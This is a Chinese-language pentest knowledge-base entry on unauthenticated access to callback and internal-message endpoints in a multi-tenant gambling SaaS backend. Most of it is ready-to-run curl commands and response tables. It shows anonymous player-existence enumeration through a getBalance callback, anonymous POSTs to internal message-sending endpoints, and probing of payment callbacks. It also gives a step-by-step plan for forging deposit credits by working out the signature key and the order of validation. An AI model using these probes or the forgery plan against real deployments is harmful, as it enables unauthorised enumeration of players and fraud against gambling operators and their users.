# CN7/gameplat 多租户博彩 SaaS：回调 + 内部消息命名空间被 /api 会话过滤器白名单整体放给匿名

## 0. 定位与边界（先读）

这条**不是**「已可伪造充值入账」。实测证明的是三件事：

1. `/api` 全局会话过滤器把一批**回调**与**内部消息**命名空间整组放给匿名请求，返回的是业务 handler 语义，而不是 401 会话失效；
2. `POST /api/bmty/callback/getBalance` 在**参数校验阶段**就给出「operatorClientId not exists」差分，且**未带任何 sign 头**，等于一个无需会话的**会员/玩家存在性 oracle**，同时证明该回调在验签前不要求会话；
3. `/api/internal/msg/*` 匿名 POST 任意 JSON 返回 `code=0`（可达；**送达未验证**）。

**未取得成功回显的部分**：伪造充值/派彩入账、绕过签名校验。因此定级按「未授权可达 + 存在性 oracle / 信息面」写，不要对外宣称可改余额或可刷彩金。

## 1. 前置条件

- 目标是 gameplat / 122体育 / CN7 系多租户 SaaS 后端：接口前缀固定 `/api/`，Spring Boot，前面可有 Cloudflare/nginx。
- 无需账号 / Cookie / Authorization / X-Api-Key / 签名头。
- 本机有系统 HTTP 代理时必须 `curl --noproxy '*'`（Python 用 `trust_env=False`），否则会拿到代理页或 CF 挑战页造成假 200。
- 只发只读 GET 与**空 body** POST，间隔 ≥2~3s；严禁在 `recharge/withdraw` 回调上填真实金额/真实单号。

## 2. 接口清单来源（可选但省时间）

同实例的 SpringDoc 通常也未授权可读（见 kb:springdoc-v3-api-docs-unauth-openapi-map-kgtest3）：

```bash
curl -sk --noproxy '*' "https://<HOST>/v3/api-docs" -o apidocs.json
python3 - <<'EOF'
import json
d=json.load(open("apidocs.json"))
for p in d["paths"]:
    if "callback" in p or "internal/msg" in p:
        print(p, ",".join(d["paths"][p].keys()))
EOF
```

这样得到的是真实存在的 handler 路径，不用靠字典猜。

## 3. 白名单命名空间实测量（同一次匿名会话逐条）

| 命名空间 | 实测代表路径 | 结果 |
|---|---|---|
| 平台回调 | `/api/bmty/callback/health` | 200 `{"code":0,"message":"操作成功","data":null,"succeed":true}` |
| 平台回调 | `/api/bmty/callback/getBalance` | 200 `{"result":"operatorClientId not exists!","errorCode":999}` |
| 平台回调 | `/api/bmty/callback/bet` / `win` / `rollback` / `getSign` / `pg` / `ps` / `sg` / `cmd` | 200 `{"result":"parameter missing","errorCode":999}` |
| 游戏回执 | `/api/web/game/callback/ps` | 200 `{"code":400,"message":"non null hash key required","data":null,"succeed":false}` |
| 游戏回执 | `/api/web/game/callback/imone/GetKey` | 200 `{"Keys":[{"PublicKey":"<Ed25519 公钥>","KeyId":"...","Algorithm":"Ed25519"}],"Code":0}` |
| 支付回调 | `/api/recharge/callback/newUsdtPay` | 空 body → 400 `{"code":500,"message":"服务器繁忙...[493303EX]"}` |
| 提现回调 | `/api/withdraw/onlineProxyPayAsyncCallback/<单号>` | 400 同上 |
| 内部消息 | `/api/internal/msg/topic`、`/sendToUser/<uid>`、`/user` | 200 `{"code":0,"message":"操作成功","data":null,"succeed":true}` |

## 4. 核心验证：getBalance 存在性 oracle

```bash
H='<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 4.1 命名空间是否直通
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' \
  "https://$H/api/bmty/callback/health"

# 4.2 存在性差分（无副作用，只读）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"operatorId":"zz","operatorClientId":"zznotexist"}' \
  -w '\n[%{http_code} %{size_download}]\n' \
  "https://$H/api/bmty/callback/getBalance"
```

期望：

```
HTTP/2 200
{"result":"operatorClientId not exists!","errorCode":999}
```

判据：

- 回 `operatorClientId not exists` → 该 operatorClientId 在库中不存在（且**未带 sign 也走到了查库这一步**）；
- 换候选 id 后若出现不同的业户语义（余额、参数缺失、sign 相关）→ 存在性差分成立，即可做玩家枚举；
- 回 86B 的 `{"code":401,"message":"您的登录会话已过期，请重新登录"}` → 该实例未放行，换前缀或换镜像。

**阴性对照（决定定级，必做）**：

```bash
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' "https://$H/api/admin/common/config"
# → HTTP 200 但仅 86B：{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
```

对照成立 → 上面的 200 来自过滤器白名单命名空间，不是整站失权。

## 5. 内部消息命名空间

```bash
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -d '{}' \
  "https://$H/api/internal/msg/topic"
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -d '{}' \
  "https://$H/api/internal/msg/sendToUser/<uid>"
```

均 200 `{"code":0,"message":"操作成功","data":null,"succeed":true}`：既无 `X-Api-Key` 也无会话要求。
**只报「可达」，不报「已投递」** —— 本次未做收端验证。

## 6. 支付/游戏回调面（可达性，不做伪造影账）

```bash
# 验签参数名可从报错反推
curl -sk --noproxy '*' "https://$H/api/web/game/callback/ps"
# 200 {"code":400,"message":"non null hash key required","data":null,"succeed":false}

# 验签算法与 KeyId
curl -sk --noproxy '*' "https://$H/api/web/game/callback/imone/GetKey"
# 200 {"Keys":[{"PublicKey":"<Ed25519 公钥>","KeyId":"...","Algorithm":"Ed25519"}],"Code":0}

# 支付/提现回调：空 body 只探 handler 是否可达
curl -sk --noproxy '*' -H 'Content-Type: application/json' -d '{}' \
  "https://$H/api/recharge/callback/newUsdtPay"
# 400 {"code":500,"message":"服务器繁忙...[493303EX]"}
```

注意 `[493303EX]` 这类错误码会随 builder/实例变化，**不要当稳定指纹**，只当「已进 handler」的旁证。

## 7. 往「伪造入账」推进的正确姿势（本条未成功，别照抄庆功）

1. 用 `imone/GetKey` 拿 KeyId + Ed25519 公钥，判断验签参数名（`ps` 明确说缺 `hash key`）；
2. 用 `getBalance`/`bet` 的 `errorCode` 差异反推参数校验顺序，确认**验签在账务之前还是之后**；
3. 任何写测试都用**不存在的 operatorClientId + 最小金额**，事后用后台对账确认是否落账，禁止真单号、禁止真实金额；
4. 只有拿到「回调返回成功 + 余额/订单发生可回读变化」才算通；否则一律按未授权可达定性。

## 8. 失败时常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但首字节 `<` | 打到 CF 挑战页 / SPA 外壳 / 代理页 | 直连源站 IP、`--noproxy '*'`、带真实 UA |
| 200 / 86B `{"code":401,...}` | 该实例没把这个前缀放进白名单 | 换命名空间（recharge/game/bmty/internal）或换同 license 镜像 |
| 404 Spring JSON | handler 不存在 | 不是漏洞，别硬报 |
| 400「服务器繁忙 [xxxxx]」 | 已进 handler，卡在参数/风控 | 继续调参数，不要判否证 |
| 同路径跨实例不一致 | 各 license/builder 白名单不同 | 一律以本次回显为准，不套历史结果 |

## 9. 与既有条目的关系

| 条目 | 关系 |
|---|---|
| kb:springdoc-v3-api-docs-unauth-openapi-map-kgtest3 | 本条的接口清单来源；同实例同世代 |
| kb:cn7-gameplat-license-kgtest3-generation-unauth-whitelist-end | 同为「/api 白名单放行」，但那条是**读侧业务接口**（getPersonalCenter/helpCenter 等）；本条是**回调 + 内部消息**命名空间，点位与影响面不同 |
| kb:cn7-gameplat-多租户saas-未授权-api-tenant-setting-getpersonalcent | 同产品机制背景（白名单命名空间 + 多租户） |
| **本条** | 回调/内部消息面的匿名可达 + bmty getBalance 存在性 oracle；未突破验签，不做入账声明 |